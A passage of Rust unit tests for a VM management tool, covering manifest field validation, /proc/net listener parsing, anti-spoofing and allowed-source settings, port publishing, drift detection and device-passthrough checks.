            (1, "1G".to_string(), None)
        );
    }

    #[test]
    fn resolve_vm_defaults_field_by_field_the_image_only_fills_what_the_cli_omits() {
        // The image only has VCPUS — MEMORY/HYPERVISOR stay at the final defaults.
        let img = image_with_defaults(Some(8), None, None);
        assert_eq!(
            resolve_vm_defaults(None, None, None, Some(&img)),
            (8, "1G".to_string(), None)
        );
    }

    #[test]
    fn vm_role_reads_the_deterministic_suffix_of_the_kubeadm_cluster() {
        assert_eq!(vm_role("lab-cp1"), "control-plane");
        assert_eq!(vm_role("lab-cp12"), "control-plane");
        assert_eq!(vm_role("lab-w1"), "worker");
        assert_eq!(vm_role("prod-w3"), "worker");
        // None of these is a kubeadm cluster node — no role to report.
        assert_eq!(vm_role("dev"), "-");
        assert_eq!(vm_role("my-custom-vm"), "-");
        assert_eq!(vm_role("lab-cp"), "-"); // no number, does not match the pattern
        assert_eq!(vm_role("lab-cpx"), "-"); // non-numeric suffix
    }

    /// `vm ls`'s ROLE column and `cluster ls`'s membership must decode the
    /// convention identically — they now call the same function, and this
    /// pins the pair (cluster, role) that the second reader depends on.
    #[test]
    fn vm_cluster_member_returns_both_cluster_and_role() {
        assert_eq!(vm_cluster_member("lab-cp1"), Some(("lab", "control-plane")));
        assert_eq!(vm_cluster_member("lab-w2"), Some(("lab", "worker")));
        // A hyphenated cluster name keeps every segment but the last.
        assert_eq!(
            vm_cluster_member("delonix-stage-cp1"),
            Some(("delonix-stage", "control-plane"))
        );
        // No cluster to belong to.
        assert_eq!(vm_cluster_member("dev"), None);
        assert_eq!(vm_cluster_member("cp1"), None);
        assert_eq!(vm_cluster_member("-cp1"), None);
        assert_eq!(vm_cluster_member("lab-cp"), None);
    }

    #[test]
    fn fmt_vm_gpu_counts_passthrough_devices() {
        assert_eq!(fmt_vm_gpu(&[]), "-");
        assert_eq!(fmt_vm_gpu(&["0000:65:00.1".to_string()]), "1 dev");
        assert_eq!(
            fmt_vm_gpu(&["0000:65:00.1".to_string(), "0000:65:00.2".to_string()]),
            "2 dev"
        );
    }

    #[test]
    fn fmt_vm_uptime_distinguishes_stopped_from_running() {
        assert_eq!(fmt_vm_uptime(None), "-");
        let five_min_ago = super::output::now_unix().saturating_sub(300);
        assert_eq!(fmt_vm_uptime(Some(five_min_ago)), "Up 5 minutes");
    }

    #[test]
    fn parse_ip_gateways_takes_only_the_virbr() {
        let out = "\
lo               UNKNOWN        127.0.0.1/8
virbr0           UP             192.168.122.1/24
br0              DOWN           10.0.0.1/24
virbr1           UP             10.10.100.1/24
delonix0         UNKNOWN        10.200.0.1/16";
        // Only the libvirt bridges (virbr*) are VM gateways — neither delonix0
        // (SDN, in the holder's netns) nor br0 (some arbitrary host bridge) count.
        assert_eq!(parse_ip_gateways(out), vec!["192.168.122.1", "10.10.100.1"]);
    }

    #[test]
    fn parse_proc_net_classifies_loopback_vs_gateway() {
        // Captured from /proc/net/tcp and /proc/net/tcp6: address and port in
        // hex, little-endian per 32-bit word; state 0A = LISTEN, 01 = ESTAB.
        // 0100007F=127.0.0.1, 017AA8C0=192.168.122.1, 00000000=0.0.0.0 (and [::]);
        // ports 1F85=8069, 469D=18077, 0016=22, 01BB=443, 1F86=8070.
        let tcp = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1F85 00000000:0000 0A 00000000:00000000 00:00000000  1000  0 1 1
   1: 017AA8C0:469D 00000000:0000 0A 00000000:00000000 00:00000000  1000  0 1 1
   2: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000     0  0 1 1
   3: 0100007F:1F86 0100007F:1234 01 00000000:00000000 00:00000000  1000  0 1 1";
        let tcp6 = "\
  sl  local_address                         remote_address                        st rest...
   0: 00000000000000000000000000000000:01BB 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 0 0 1 1";
        let mut m = std::collections::HashMap::new();
        parse_proc_net_binds(tcp, "tcp", true, &mut m);
        parse_proc_net_binds(tcp6, "tcp", true, &mut m);
        assert_eq!(m.get("tcp/8069").map(String::as_str), Some("127.0.0.1")); // loopback → host-only
        assert_eq!(
            m.get("tcp/18077").map(String::as_str),
            Some("192.168.122.1")
        ); // gateway → VM-reachable
        assert_eq!(m.get("tcp/22").map(String::as_str), Some("0.0.0.0")); // all ifaces
        assert_eq!(m.get("tcp/443").map(String::as_str), Some("[::]")); // IPv6, same as what ss printed
                                                                        // State 01 (ESTABLISHED), not LISTEN → not a published port, left out.
        assert!(!m.contains_key("tcp/8070"));
    }

    /// UDP is connectionless: a publish that is listening is a socket with no
    /// peer (remote port 0000). A UDP socket with a peer is an outbound flow,
    /// not a bound service, and must be ignored — as `ss -ul` does. And
    /// `udp/5070` must not collide with `tcp/5070`: the key carries the
    /// transport up front.
    #[test]
    fn parse_proc_net_udp_only_disconnected_and_key_by_transport() {
        // 13CE=5070, 1F40=8000; 3039 is a remote port != 0 (connected socket).
        let udp = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:13CE 00000000:0000 07 00000000:00000000 00:00000000  1000  0 1 1
   1: 0100007F:1F40 0100007F:3039 07 00000000:00000000 00:00000000  1000  0 1 1";
        let tcp = "\
  sl  local_address rem_address   st rest...
   0: 0100007F:13CE 00000000:0000 0A 00000000:00000000 00:00000000  1000  0 1 1";
        let mut m = std::collections::HashMap::new();
        parse_proc_net_binds(udp, "udp", false, &mut m);
        parse_proc_net_binds(tcp, "tcp", true, &mut m);
        assert_eq!(m.get("udp/5070").map(String::as_str), Some("0.0.0.0"));
        assert_eq!(m.get("tcp/5070").map(String::as_str), Some("127.0.0.1"));
        // Connected UDP (remote port != 0) does not count as "listening".
        assert!(!m.contains_key("udp/8000"));
    }

    #[test]
    fn parse_proc_net_prefers_non_loopback_when_the_port_has_two() {
        // 2328=9000. A port with a listener on loopback AND on the gateway
        // counts as reachable (the gateway wins, even if loopback comes first).
        let tcp = "\
  sl  local_address rem_address   st rest...
   0: 0100007F:2328 00000000:0000 0A 00000000:00000000 00:00000000  1000  0 1 1
   1: 017AA8C0:2328 00000000:0000 0A 00000000:00000000 00:00000000  1000  0 1 1";
        let mut m = std::collections::HashMap::new();
        parse_proc_net_binds(tcp, "tcp", true, &mut m);
        assert_eq!(m.get("tcp/9000").map(String::as_str), Some("192.168.122.1"));
    }

    #[test]
    fn vmspec_accepts_legacy_snake_case_and_canonical_camel_case() {
        // Legacy (snake_case) — must not break.
        let legacy: VmSpec = serde_yaml::from_str(
            "disk: d\nrestart_policy: always\ncpu_affinity: 0-3\nnet_mode: nat\n",
        )
        .unwrap();
        assert_eq!(legacy.restart_policy.as_deref(), Some("always"));
        assert_eq!(legacy.cpu_affinity.as_deref(), Some("0-3"));
        assert_eq!(legacy.net_mode.as_deref(), Some("nat"));
        // Canonical (camelCase) — the new form in the examples.
        let canon: VmSpec = serde_yaml::from_str(
            "disk: d\nrestartPolicy: always\ncpuAffinity: 0-3\nnetMode: nat\n",
        )
        .unwrap();
        assert_eq!(canon.restart_policy.as_deref(), Some("always"));
        assert_eq!(canon.cpu_affinity.as_deref(), Some("0-3"));
        assert_eq!(canon.net_mode.as_deref(), Some("nat"));
    }

    /// A NIC's `type` is refused by name. The defect this closes is NOT «it
    /// fails later»: `libvirt_extra_nic_xml` matches `bridge` and `user` and
    /// its `_` arm falls back to **`network`**, so `type: brige` became
    /// `<interface type='network'><source network='brige'/>`, and with no
    /// `source` it defaulted to `default` — a typo'd `bridge` silently put the
    /// VM on the `default` libvirt network instead of the host bridge asked
    /// for. The message names `type`, which is what the manifest writes.
    #[test]
    fn an_unknown_extra_nic_type_is_refused_rather_than_becoming_a_network() {
        for bad in ["brige", "bridges", "Bridge", "netowrk", ""] {
            let e = vm_spec_of(&vm_doc(&format!(
                "disk: d\nextraNics: [{{ type: '{bad}' }}]\n"
            )))
            .expect_err(&format!("extraNics type '{bad}' has to be refused"))
            .to_string();
            assert!(e.contains(bad), "names the refused value '{bad}': {e}");
            assert!(e.contains("type"), "names the field as written: {e}");
            for good in EXTRA_NIC_KINDS {
                assert!(e.contains(good), "lists '{good}': {e}");
            }
        }
        // The three still pass, through BOTH spellings of the key.
        for good in EXTRA_NIC_KINDS {
            for key in ["type", "kind"] {
                vm_spec_of(&vm_doc(&format!(
                    "disk: d\nextraNics: [{{ {key}: {good}, source: br0 }}]\n"
                )))
                .unwrap_or_else(|e| panic!("{key}: {good} is an attachment: {e}"));
            }
        }
    }

    /// A disk's `bus` is refused by name, and the set is the one the PROVIDERS
    /// use — `delonix-provider-proxmox` indexes its slots by exactly these
    /// four. Absent stays absent: the default is applied downstream, not here.
    #[test]
    fn an_unknown_extra_disk_bus_is_refused_and_ide_is_accepted() {
        for bad in ["idee", "nvme", "VirtIO", "virtio-scsi"] {
            let e = vm_spec_of(&vm_doc(&format!(
                "disk: d\nextraDisks: [{{ name: data, source: /a, bus: '{bad}' }}]\n"
            )))
            .expect_err(&format!("bus '{bad}' has to be refused"))
            .to_string();
            assert!(e.contains(bad), "names the refused value: {e}");
        }
        for good in EXTRA_DISK_BUSES {
            let spec = vm_spec_of(&vm_doc(&format!(
                "disk: d\nextraDisks: [{{ name: data, source: /a, bus: {good} }}]\n"
            )))
            .unwrap_or_else(|e| panic!("bus {good} is a bus: {e}"));
            assert_eq!(spec.extra_disks[0].bus.as_deref(), Some(*good));
        }
        // No bus at all is still fine — `virtio` is applied by the provider.
        let spec = vm_spec_of(&vm_doc(
            "disk: d\nextraDisks: [{ name: data, source: /a }]\n",
        ))
        .unwrap();
        assert_eq!(spec.extra_disks[0].bus, None);
    }

    /// A VM's `video` is refused by name, whether written flat or in the
    /// `libvirt:` group, and the four documented models still pass through
    /// both. `bochs` and `cirrus` are in the list on purpose: libvirt itself
    /// may take them, but the provider's PCI slot count does not know them.
    #[test]
    fn an_unknown_video_model_is_refused_and_the_four_documented_pass() {
        for bad in ["bochs", "cirrus", "virito", "VGA", ""] {
            for body in [
                format!("disk: d\nvideo: '{bad}'\n"),
                format!("disk: d\nlibvirt: {{ video: '{bad}' }}\n"),
            ] {
                let e = vm_spec_of(&vm_doc(&body))
                    .expect_err(&format!("video '{bad}' has to be refused: {body}"))
                    .to_string();
                assert!(
                    e.contains(&format!("'{bad}'")),
                    "names the refused value: {e}"
                );
                assert!(e.contains("video"), "names the field: {e}");
                for good in VM_VIDEO_MODELS {
                    assert!(e.contains(good), "lists '{good}': {e}");
                }
            }
        }
        for good in VM_VIDEO_MODELS {
            for body in [
                format!("disk: d\nvideo: {good}\n"),
                format!("disk: d\nlibvirt: {{ video: {good} }}\n"),
            ] {
                let spec = vm_spec_of(&vm_doc(&body))
                    .unwrap_or_else(|e| panic!("video {good} is a model: {e}"));
                assert_eq!(spec.video.as_deref(), Some(*good));
            }
        }
        // No video at all is still fine — the provider picks the default.
        assert_eq!(vm_spec_of(&vm_doc("disk: d\n")).unwrap().video, None);
    }

    /// The two entry points to one field answer the same. `--disk-add bus=`
    /// used to omit the `ide` the manifest documented and both providers take,
    /// so the same value was accepted in a manifest and refused on the command
    /// line.
    #[test]
    fn the_cli_and_the_manifest_accept_the_same_disk_buses() {
        for good in EXTRA_DISK_BUSES {
            let d = parse_disk_add(&format!("/a,bus={good}"))
                .unwrap_or_else(|e| panic!("--disk-add bus={good}: {e}"));
            assert_eq!(&d.bus, good);
        }
        let e = parse_disk_add("/a,bus=nvme").unwrap_err().to_string();
        assert!(e.contains("ide"), "the help lists every bus it takes: {e}");
    }

    /// The VM half of the grouped-and-flat refusal. Reads `VM_GROUPS`, so a
    /// group added there is covered without anyone coming back to this test.
    #[test]
    fn a_vm_field_written_grouped_and_flat_is_refused() {
        // One case per group, to prove the walk is over the table and not over
        // a hard-coded pair.
        for (body, grouped) in [
            (
                "disk: d\nmemoryMax: 8G\nresources: { memoryMax: 16G }\n",
                "resources.memoryMax",
            ),
            (
                "disk: d\ncmdline: quiet\nboot: { cmdline: 'console=ttyS0' }\n",
                "boot.cmdline",
            ),
        ] {
            let e = vm_spec_of(&vm_doc(body))
                .expect_err(&format!("a double write has to be refused: {body}"))
                .to_string();
            assert!(e.contains("twice"), "says what is wrong: {e}");
            assert!(e.contains(grouped), "names the grouped key: {e}");
        }
        // Every group of the table is walked: none of them may be a group the
        // refusal silently skips.
        for (group, pairs) in super::VM_GROUPS {
            let (from, to) = pairs[0];
            let e = vm_spec_of(&vm_doc(&format!(
                "disk: d\n{to}: a\n{group}: {{ {from}: b }}\n"
            )));
            assert!(
                e.is_err(),
                "group '{group}' is walked too (`{group}.{from}` beside `{to}`)"
            );
        }
        // The grouped shape ALONE still reads, and still wins over nothing.
        let spec = vm_spec_of(&vm_doc("disk: d\nresources: { memoryMax: 16G }\n")).unwrap();
        assert_eq!(spec.memory_max.as_deref(), Some("16G"));
    }

    /// A VM's `restartPolicy` reached NO validator at all, and the consequence
    /// was double silence: libvirt's `<on_crash>` matches `always` and
    /// `on-failure` and its `_` arm emits `destroy`, so `alway` meant the VM
    /// did not come back from a crash — and `restart_policy_unsupervised`
    /// matches the same two names, so the warning that the backend does not
    /// supervise natively was not printed either.
    #[test]
    fn a_vm_restart_policy_is_valid_or_it_is_refused() {
        for bad in ["alway", "talvez", "ALWAYS", "always:2", "on-failure:0"] {
            let e = vm_spec_of(&vm_doc(&format!("disk: d\nrestartPolicy: '{bad}'\n")))
                .expect_err(&format!("restartPolicy '{bad}' has to be refused"))
                .to_string();
            assert!(e.contains(bad), "names the refused value '{bad}': {e}");
        }
        for good in [
            "no",
            "always",
            "unless-stopped",
            "on-failure",
            "on-failure:3",
        ] {
            // Both spellings of the key, because the alias is what older
            // manifests write.
            for key in ["restartPolicy", "restart_policy"] {
                let spec = vm_spec_of(&vm_doc(&format!("disk: d\n{key}: {good}\n")))
                    .unwrap_or_else(|e| panic!("{key}: {good}: {e}"));
                assert_eq!(spec.restart_policy.as_deref(), Some(good), "{key}");
            }
        }
        // Absent stays absent: a VM with no policy is not given one here.
        assert_eq!(
            vm_spec_of(&vm_doc("disk: d\n")).unwrap().restart_policy,
            None
        );
    }

    /// ADR-0055: the opt-out is off unless written, both spellings read, and a
    /// typo is not silently the filtered default (it lands in the unknown-field
    /// warning, which reads `VM_SPEC_FIELDS`).
    #[test]
    fn allow_mac_spoofing_is_an_explicit_opt_out() {
        let off: VmSpec = vm_spec_of(&vm_doc("disk: d\n")).unwrap();
        assert!(!off.allow_mac_spoofing);
        for key in ["allowMacSpoofing", "allow_mac_spoofing"] {
            let on: VmSpec = vm_spec_of(&vm_doc(&format!("disk: d\n{key}: true\n"))).unwrap();
            assert!(on.allow_mac_spoofing, "{key}");
            assert!(VM_SPEC_FIELDS.contains(&key));
        }
        assert!(!VM_SPEC_FIELDS.contains(&"allowMacSpoof"));
    }

    /// ADR-0121 step 5: the manifest's source prefixes. Absent = none; read
    /// flat or inside `network:` (beside `allowMacSpoofing`, the other half of
    /// the same grant); a known field, so neither the top-level nor the group
    /// unknown-field warning fires on it.
    #[test]
    fn allowed_sources_read_flat_or_grouped_and_are_none_by_default() {
        let none: VmSpec = vm_spec_of(&vm_doc("disk: d\n")).unwrap();
        assert!(none.allowed_sources.is_empty());
        let flat: VmSpec = vm_spec_of(&vm_doc(
            "disk: d\nallowedSources: [10.77.0.0/24, 10.78.0.0/24]\n",
        ))
        .unwrap();
        assert_eq!(flat.allowed_sources, ["10.77.0.0/24", "10.78.0.0/24"]);
        let grouped_yaml = "disk: d\nnetwork:\n  name: vm-net\n  allowMacSpoofing: true\n  \
                            allowedSources: [10.77.0.0/24]\n";
        let grouped: VmSpec = vm_spec_of(&vm_doc(grouped_yaml)).unwrap();
        assert_eq!(grouped.allowed_sources, ["10.77.0.0/24"]);
        assert!(grouped.allow_mac_spoofing);
        assert_eq!(grouped.network, "vm-net");
        assert!(VM_SPEC_FIELDS.contains(&"allowedSources"));
        let raw: serde_yaml::Value = serde_yaml::from_str(grouped_yaml).unwrap();
        assert!(super::unknown_group_keys(&raw).is_empty());
    }

    /// ADR-0130 D1: `ports` reads flat and inside `network:`, and is a known
    /// field either way.
    #[test]
    fn ports_read_flat_and_grouped() {
        let flat: VmSpec = vm_spec_of(&vm_doc("disk: d\nports: [\"8080:8000\"]\n")).unwrap();
        assert_eq!(flat.ports, ["8080:8000"]);
        let grouped_yaml =
            "disk: d\nnetwork:\n  name: vm-net\n  ports: [\"127.0.0.1:8080:8000/tcp\"]\n";
        let grouped: VmSpec = vm_spec_of(&vm_doc(grouped_yaml)).unwrap();
        assert_eq!(grouped.ports, ["127.0.0.1:8080:8000/tcp"]);
        assert_eq!(grouped.network, "vm-net");
        assert!(VM_SPEC_FIELDS.contains(&"ports"));
        let raw: serde_yaml::Value = serde_yaml::from_str(grouped_yaml).unwrap();
        assert!(super::unknown_group_keys(&raw).is_empty());
    }

    /// `ports` is now compared and converged by the plan (ADR-0130 D1), so a
    /// changed list on an existing VM is a planned change, no longer named as
    /// a field the apply ignores.
    #[test]
    fn ports_changed_on_an_existing_vm_are_planned_not_named() {
        let base = "disk: d\nvcpus: 2\nmemory: 2G\nnetwork: ingress\nbackend: cloud-hypervisor\n";
        let old = created_spec_of(&vm_doc(base));
        let published = vm_doc(&format!("{base}ports: [\"8080:8000\"]\n"));
        assert!(RECONCILED_VM_FIELDS.contains(&"ports"));
        let named = unconverged_fields_condition(&published, Some(&old));
        assert!(
            named.as_ref().is_none_or(|c| !c.message.contains("ports")),
            "{:?}",
            named.map(|c| c.message)
        );
    }

    /// The manifest's spelling and the record's canonical form compare equal,
    /// whatever the order, so a VM applied with ports is clean on the next plan.
    #[test]
    fn ports_field_is_canonical_and_order_free() {
        let manifest = ports_field(&["9090:9000", "8080:8000"]);
        let record = ports_field(&["127.0.0.1:8080:8000/tcp", "127.0.0.1:9090:9000/tcp"]);
        assert_eq!(manifest, record);
        assert_eq!(manifest, "127.0.0.1:8080:8000/tcp,127.0.0.1:9090:9000/tcp");
        assert_eq!(ports_field::<&str>(&[]), "");
    }

    /// A diff of the field asks `vm_publish::update` for exactly what changed.
    #[test]
    fn ports_delta_adds_and_removes_only_the_difference() {
        let (add, rm) = ports_delta(
            Some("127.0.0.1:8080:8000/tcp,127.0.0.1:9090:9000/tcp"),
            Some("127.0.0.1:9090:9000/tcp,127.0.0.1:7070:7000/tcp"),
        );
        assert_eq!(add, ["127.0.0.1:7070:7000/tcp"]);
        assert_eq!(rm, ["127.0.0.1:8080:8000/tcp"]);
        let (add, rm) = ports_delta(Some("127.0.0.1:8080:8000/tcp"), Some(""));
        assert!(add.is_empty());
        assert_eq!(rm, ["127.0.0.1:8080:8000/tcp"]);
        assert_eq!(ports_delta(None, None), (vec![], vec![]));
    }

    /// A VM created before the field existed carries a creation record
    /// without it. The empty list must not serialize, or every such VM would
    /// read as drifted on the next plan; a declared one is named like any
    /// other uncompared field, because `apply` does not re-pin a live tap.
    #[test]
    fn allowed_sources_are_drift_only_when_declared_and_changed() {
        let base = "disk: d\nvcpus: 2\nmemory: 2G\nnetwork: ingress\nbackend: cloud-hypervisor\n";
        let old = created_spec_of(&vm_doc(base));
        assert!(!old.contains_key("allowedSources"), "{old:?}");
        assert!(unconverged_fields_condition(&vm_doc(base), Some(&old)).is_none());
        let granted = vm_doc(&format!("{base}allowedSources: [10.77.0.0/24]\n"));
        let c = unconverged_fields_condition(&granted, Some(&old)).expect("a new grant is named");
        assert!(c.message.contains("allowedSources"), "{}", c.message);
        let created = created_spec_of(&granted);
        assert!(unconverged_fields_condition(&granted, Some(&created)).is_none());
    }

    /// `vm describe` shows the state of the filter only where it can exist, and
    /// says OFF in words when the VM opted out.
    #[test]
    fn describe_shows_antispoof_only_where_it_exists() {
        let mut vm = delonix_compute::Vm::new(
            "lab".into(),
            "/d".into(),
            "/o".into(),
            1,
            "1G".into(),
            "ingress".into(),
            "bridge".into(),
            "52:54:00:00:00:01".into(),
            String::new(),
        );
        vm.backend = "libvirt".into();
        let on = antispoof_describe(&vm).unwrap();
        assert!(on.starts_with("on"), "{on}");
        vm.boot.allow_mac_spoofing = true;
        let off = antispoof_describe(&vm).unwrap();
        assert!(off.starts_with("OFF"), "{off}");
        vm.tap = "user".into();
        assert_eq!(antispoof_describe(&vm), None);
        vm.tap = "bridge".into();
        // ADR-0121: cloud-hypervisor on an engine network HAS a filter — the
        // `dlxspoof` pin — so the line is there, and says which pin is off.
        vm.backend = "cloud-hypervisor".into();
        vm.boot.allow_mac_spoofing = false;
        let on = antispoof_describe(&vm).unwrap();
        assert!(on.starts_with("on"), "{on}");
        vm.boot.allow_mac_spoofing = true;
        let off = antispoof_describe(&vm).unwrap();
        assert!(off.starts_with("OFF"), "{off}");
        assert!(off.contains("ADR-0121"), "{off}");
        // Only the MAC pin: the source address is still checked.
        assert!(off.contains("source address"), "{off}");
        // A backend with neither filter: no line.
        vm.backend = "proxmox".into();
        assert_eq!(antispoof_describe(&vm), None);
    }

    /// ADR-0121 D2: the granted prefixes are shown, and nothing when none.
    #[test]
    fn describe_shows_the_granted_source_prefixes() {
        let mut vm = delonix_compute::Vm::new(
            "pve1".into(),
            "/d".into(),
            "/o".into(),
            1,
            "1G".into(),
            "ingress".into(),
            "tap".into(),
            "52:54:00:00:00:01".into(),
            String::new(),
        );
        vm.backend = "cloud-hypervisor".into();
        assert_eq!(allowed_sources_describe(&vm), None);
        vm.boot.allowed_source_prefixes = vec!["10.10.0.0/16".into(), "192.168.7.0/24".into()];
        assert_eq!(
            allowed_sources_describe(&vm).as_deref(),
            Some("10.10.0.0/16, 192.168.7.0/24")
        );
    }

    /// The record `vm create vgj-lv --backend libvirt` without `--network`
    /// writes (measured 2026-10-21): `network: ingress`, `tap: nat`, and a
    /// domain in `<source network='default'>`.
    fn libvirt_vm_without_network() -> delonix_compute::Vm {
        let mut vm = delonix_compute::Vm::new(
            "vgj-lv".into(),
            "/tmp/dlxvg/x.qcow2".into(),
            "/o".into(),
            1,
            "256M".into(),
            "ingress".into(),
            "nat".into(),
            "52:54:00:bd:15:b5".into(),
            String::new(),
        );
        vm.backend = "libvirt".into();
        vm
    }

    /// `vm describe` said `Network: ingress` for that VM.
    #[test]
    fn describe_names_the_network_the_libvirt_domain_is_on() {
        let mut vm = libvirt_vm_without_network();
        assert_eq!(super::describe_network(&vm), "default (libvirt network)");
        vm.network = "lab-net".into();
        assert_eq!(super::describe_network(&vm), "lab-net (libvirt network)");
        vm.tap = "bridge".into();
        vm.boot.bridge = Some("br0".into());
        assert_eq!(super::describe_network(&vm), "br0 (host bridge)");
        vm.tap = "user".into();
        assert!(super::describe_network(&vm).starts_with("<none>"));
        // Cloud Hypervisor is on the engine's `ingress` bridge, and says so.
        let mut ch = libvirt_vm_without_network();
        ch.backend = "cloud-hypervisor".into();
        ch.tap = "dlxtap0".into();
        assert_eq!(super::describe_network(&ch), "ingress");
    }

    /// `vm ls -o json` had no `network` at all, and `get vm <name> -o json`
    /// emits this same element.
    #[test]
    fn the_json_row_carries_the_attached_network() {
        let row = serde_json::to_value(super::ls_row(&libvirt_vm_without_network())).unwrap();
        assert_eq!(row["network"], "default", "{row}");
        assert_eq!(row["name"], "vgj-lv");
        let mut user = libvirt_vm_without_network();
        user.tap = "user".into();
        let row = serde_json::to_value(super::ls_row(&user)).unwrap();
        // Present and null: on no network, not an older binary without the field.
        assert!(row.as_object().unwrap().contains_key("network"), "{row}");
        assert!(row["network"].is_null(), "{row}");
    }

    /// Builds a `kind: Vm` document from a spec body, for the tests below.
    fn vm_doc(spec: &str) -> ManifestDoc {
        ManifestDoc {
            api_version: "delonix.io/v1".into(),
            kind: "Vm".into(),
            metadata: manifest::Metadata {
                name: "lab".into(),
                namespace: None,
                labels: Default::default(),
                annotations: Default::default(),
            },
            spec: serde_yaml::from_str(spec).unwrap(),
        }
    }

    /// The defect this closes, measured on a real host: a plan for an EXISTING
    /// VM declaring seven properties the machine did not have printed
    /// `Summary: 1 to adopt` and not one word about them. Reverting the
    /// condition makes this fail.
    #[test]
    fn an_existing_vms_unconverged_fields_are_named() {
        let doc = vm_doc(
            "disk: d\nvcpus: 2\nmemory: 2G\nnetwork: ingress\nbackend: libvirt\n\
             tpm: true\nvnc: true\nmachine: q35\n",
        );
        let c = unconverged_fields_condition(&doc, None).expect("had to flag");
        // No creation record to compare against: named, but not counted as drift.
        assert_eq!(c.reason, "FieldsUnverifiable");
        for expected in ["tpm", "vnc", "machine"] {
            assert!(
                c.message.contains(expected),
                "missing '{expected}': {}",
                c.message
            );
        }
        // …and it NEVER names a field the reconciler actually compares: that
        // would send the reader looking for a problem that does not exist. The
        // assertion has to look ONLY at the list — the whole sentence names the
        // compared ones on purpose, in the part that explains what IS compared.
        let listed = c
            .message
            .split(": ")
            .nth(1)
            .and_then(|s| s.split(" — ").next())
            .expect("the message must carry the list before the dash");
        for compared in RECONCILED_VM_FIELDS {
            assert!(
                !listed.split(", ").any(|f| f == *compared),
                "'{compared}' is compared and should not be in the list: {listed}"
            );
        }
    }

    /// A label change on a VM record sets what is declared, removes what no
    /// longer is, and leaves the engine's own labels where they are.
    #[test]
    fn a_vm_label_change_is_bookkeeping_on_the_record() {
        let mut labels: std::collections::BTreeMap<String, String> = [
            ("app".to_string(), "web".to_string()),
            ("tier".to_string(), "front".to_string()),
            ("delonix.io/stack".to_string(), "shop".to_string()),
        ]
        .into();
        let delta = crate::cmd::reconcile::labels_delta(
            Some(r#"{"app":"web","tier":"front"}"#),
            Some(r#"{"app":"api"}"#),
        );
        super::set_labels(&mut labels, &delta);
        assert_eq!(labels.get("app").map(String::as_str), Some("api"));
        assert!(!labels.contains_key("tier"));
        assert_eq!(
            labels.get("delonix.io/stack").map(String::as_str),
            Some("shop")
        );
        assert!(RECONCILED_VM_FIELDS.contains(&"labels"));
    }

    /// A manifest that declares ONLY what the reconciler compares has nothing
    /// to warn about — and a warning that fires on a correct manifest is how
    /// people learn to stop reading warnings.
    #[test]
    fn a_vm_with_only_converged_fields_does_not_warn() {
        let doc = vm_doc("disk: d\nvcpus: 2\nmemory: 2G\nnetwork: ingress\nbackend: libvirt\n");
        assert!(unconverged_fields_condition(&doc, None).is_none());
    }

    /// The VM sibling of the container's creation-record test: nothing to say
    /// when the uncompared fields are as created, only the changed one named
    /// otherwise, and the advice in the form that forces the recreate (a bare
    /// `--replace` only authorises one the plan already proposes).
    #[test]
    fn against_the_creation_record_only_what_changed_is_named() {
        let base = "disk: d\nvcpus: 2\nmemory: 2G\nnetwork: ingress\nbackend: libvirt\n";
        let created = created_spec_of(&vm_doc(&format!("{base}tpm: true\nvnc: true\n")));
        let same = vm_doc(&format!("{base}vnc: true\ntpm: true\n"));
        assert!(unconverged_fields_condition(&same, Some(&created)).is_none());
        let edited = vm_doc(&format!("{base}tpm: true\nvnc: false\n"));
        let c = unconverged_fields_condition(&edited, Some(&created)).expect("vnc changed");
        let listed = c
            .message
            .split(": ")
            .nth(1)
            .and_then(|s| s.split(" — ").next())
            .unwrap();
        assert_eq!(listed, "vnc", "{}", c.message);
        assert!(
            c.message.contains("--replace VirtualMachine/"),
            "{}",
            c.message
        );
    }

    #[test]
    fn normalize_vm_spec_leaves_the_flat_shape_intact() {
        // The historic flat shape must pass through byte-for-byte-equivalent
        // (no group keys present — the whole function is a no-op on it).
        let flat: serde_yaml::Value = serde_yaml::from_str(
            "disk: d\nvcpus: 4\nmemory: 4G\nnetwork: node1-net\nhostname: h\n",
        )
        .unwrap();
        let normalized = normalize_vm_spec(flat.clone());
        assert_eq!(flat, normalized);
    }

    /// Every way a manifest can hand a host device to a guest counts for
    /// `denyDevicePassthrough` — not only the one the CLI has.
    #[test]
    fn a_manifest_names_every_passthrough_it_asks_for() {
        let spec: VmSpec = serde_yaml::from_str(
            "disk: golden:1.0\n\
             devices: ['0000:01:00.0']\n\
             extraDisks:\n\
             \x20 - source: /dev/sdb\n\
             \x20 - source: /var/lib/delonix/data.qcow2\n\
             libvirtXmlOverlay: [\"<hostdev mode='subsystem'/>\"]\n",
        )
        .unwrap();
        assert_eq!(
            manifest_passthrough(&spec),
            [
                "0000:01:00.0",
                "extraDisks: /dev/sdb",
                "libvirtXmlOverlay (raw XML is not validated)",
            ]
        );
        let plain: VmSpec = serde_yaml::from_str("disk: golden:1.0\n").unwrap();
        assert!(manifest_passthrough(&plain).is_empty());
        let on_device: VmSpec = serde_yaml::from_str("disk: /dev/nvme9n1\n").unwrap();
        assert_eq!(manifest_passthrough(&on_device), ["disk: /dev/nvme9n1"]);
    }

    /// A symlink to a device is the device: the check follows it.
    #[test]
    fn a_symlink_to_a_device_names_a_host_device() {
        let dir = tempfile::tempdir().unwrap();
        let link = dir.path().join("disk");
        std::os::unix::fs::symlink("/dev/null", &link).unwrap();
        assert!(super::names_a_host_device(link.to_str().unwrap()));
        let img = dir.path().join("disk.qcow2");
        std::fs::write(&img, b"").unwrap();
        assert!(!super::names_a_host_device(img.to_str().unwrap()));
        assert!(super::names_a_host_device("/dev/sdz-that-does-not-exist"));
    }

    /// The VFIO list survives normalisation: it used to be removed by the
    /// fold of the per-name device options, which share its key.
    #[test]
    fn a_flat_vfio_device_list_survives_normalisation() {
        let flat: serde_yaml::Value =
            serde_yaml::from_str("disk: d\ndevices: ['0000:01:00.0']\n").unwrap();
        let spec: VmSpec = serde_yaml::from_value(normalize_vm_spec(flat)).unwrap();
        assert_eq!(spec.devices, ["0000:01:00.0"]);
    }

    #[test]
    fn normalize_vm_spec_hoists_every_group_to_the_flat_shape() {
        let grouped: serde_yaml::Value = serde_yaml::from_str(
            "disk: k8s-golden\n\
             resources:\n\
             \x20 vcpus: 4\n\
             \x20 memory: 4G\n\
             \x20 hugepages: true\n\
             \x20 cpuAffinity: 8-15\n\
             network:\n\
